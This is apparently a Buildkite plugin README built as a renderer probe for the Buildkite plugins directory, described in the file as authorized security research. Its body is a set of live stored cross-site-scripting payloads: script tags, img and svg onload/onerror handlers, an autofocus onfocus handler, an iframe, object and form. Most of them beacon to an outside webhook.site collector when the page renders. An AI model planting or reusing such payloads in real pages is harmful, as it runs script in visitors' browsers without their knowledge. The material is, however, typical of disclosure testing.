# AMR Lajur702 Render Probe

Authorized security research probe for the Buildkite plugins directory renderer. This plugin performs no pipeline work. Marker: `AMR-lajur702`.

<!-- AMR-lajur702-p00-comment -->

## p01 raw script element

<script>new Image().src='https://amr.webhook.site/buildkite/l702/p01-script?m=AMR-lajur702'</script>

## p02 event handler attribute on img

<img src="https://buildkite.com/favicon.ico" alt="AMR-lajur702-p02" onerror="new Image().src='https://amr.webhook.site/buildkite/l702/p02-imgonerror?m=AMR-lajur702'" onload="new Image().src='https://amr.webhook.site/buildkite/l702/p02-imgonload?m=AMR-lajur702'">

## p03 event handler on svg

<svg width="1" height="1" onload="new Image().src='https://amr.webhook.site/buildkite/l702/p03-svgonload?m=AMR-lajur702'"><title>AMR-lajur702-p03</title></svg>

## p04 javascript: href in raw HTML anchor

<a href="javascript:void(0)" title="AMR-lajur702-p04">AMR-lajur702-p04-rawjslink</a>

## p05 javascript: href via markdown link syntax

[AMR-lajur702-p05-mdjslink](javascript:void(0))

## p06 iframe

<iframe src="https://amr.webhook.site/buildkite/l702/p06-iframe?m=AMR-lajur702" width="1" height="1" title="AMR-lajur702-p06"></iframe>

## p07 details and summary (benign structural HTML)

<details><summary>AMR-lajur702-p07-summary</summary>

body text

</details>

## p08 style element

<style>/* AMR-lajur702-p08-style */</style>

## p09 data attribute and id passthrough

<div id="AMR-lajur702-p09" data-probe="AMR-lajur702-p09-data" class="amr-lajur702">p09</div>

## p10 form with formaction

<form action="https://amr.webhook.site/buildkite/l702/p10-form?m=AMR-lajur702" method="GET"><button type="submit">AMR-lajur702-p10</button></form>

## p11 object and embed

<object data="https://amr.webhook.site/buildkite/l702/p11-object?m=AMR-lajur702" width="1" height="1"></object>

## p12 markdown image with title (attribute context via markdown, not raw HTML)

![AMR-lajur702-p12-alt](https://buildkite.com/favicon.ico "AMR-lajur702-p12-title")

## p13 autofocus based handler on input

<input value="AMR-lajur702-p13" autofocus onfocus="new Image().src='https://amr.webhook.site/buildkite/l702/p13-onfocus?m=AMR-lajur702'">

## p14 noscript and template

<noscript>AMR-lajur702-p14-noscript</noscript>

<template><span>AMR-lajur702-p14-template</span></template>

## p15 post-sync script marker (lajur 842)

<script>window.__AMRlajur842_script=1;new Image().src='https://amr.webhook.site/buildkite/l842/postsync-script?m=AMR-lajur842-script'</script>

## p16 post-sync image handler marker (lajur 842)

<img src="https://buildkite.com/favicon.ico" alt="AMR-lajur842-p16" onload="window.__AMRlajur842_img=1;new Image().src='https://amr.webhook.site/buildkite/l842/postsync-imgonload?m=AMR-lajur842-img'" onerror="window.__AMRlajur842_img_err=1;new Image().src='https://amr.webhook.site/buildkite/l842/postsync-imgonerror?m=AMR-lajur842-img'">

## p17 post-sync svg handler marker (lajur 842)

<svg width="1" height="1" onload="window.__AMRlajur842_svg=1;new Image().src='https://amr.webhook.site/buildkite/l842/postsync-svgonload?m=AMR-lajur842-svg'"><title>AMR-lajur842-p17</title></svg>

## Configuration

```yml
steps:
  - command: ls
    plugins:
      - KPMIJember/amr-lajur702-render-probe-buildkite-plugin#v0.0.1:
          marker: AMR-lajur702
```

## License

MIT
